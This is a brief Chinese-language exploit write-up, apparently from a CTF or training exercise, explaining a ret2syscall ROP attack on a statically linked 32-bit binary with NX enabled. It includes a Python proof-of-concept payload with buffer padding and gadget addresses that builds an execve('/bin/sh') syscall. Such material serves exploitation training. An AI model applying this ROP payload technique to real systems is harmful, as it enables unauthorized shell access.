# 漏洞分析报告: ret2syscall

## 漏洞类型
**ret2syscall** - 通过ROP链构造系统调用

## 分析
- 静态链接二进制, 有大量gadgets
- NX开启, 无法执行shellcode
- 需要构造execve系统调用

## execve系统调用参数
```
eax = 0xb (11)
ebx = "/bin/sh" 地址
ecx = 0
edx = 0
int 0x80
```

## ROP链
```
pop eax; ret           -> eax = 0xb
pop edx; pop ecx; pop ebx; ret -> edx=0, ecx=0, ebx=binsh
int 0x80               -> 触发系统调用
```

## PoC
```python
payload = flat([
    'A'*112,
    0x080bb196,  # pop eax; ret
    0xb,         # eax
    0x0806eb90,  # pop edx; pop ecx; pop ebx; ret
    0,           # edx
    0,           # ecx
    0x080be408,  # ebx = /bin/sh
    0x08049421   # int 0x80
])
```

## 难度: 中级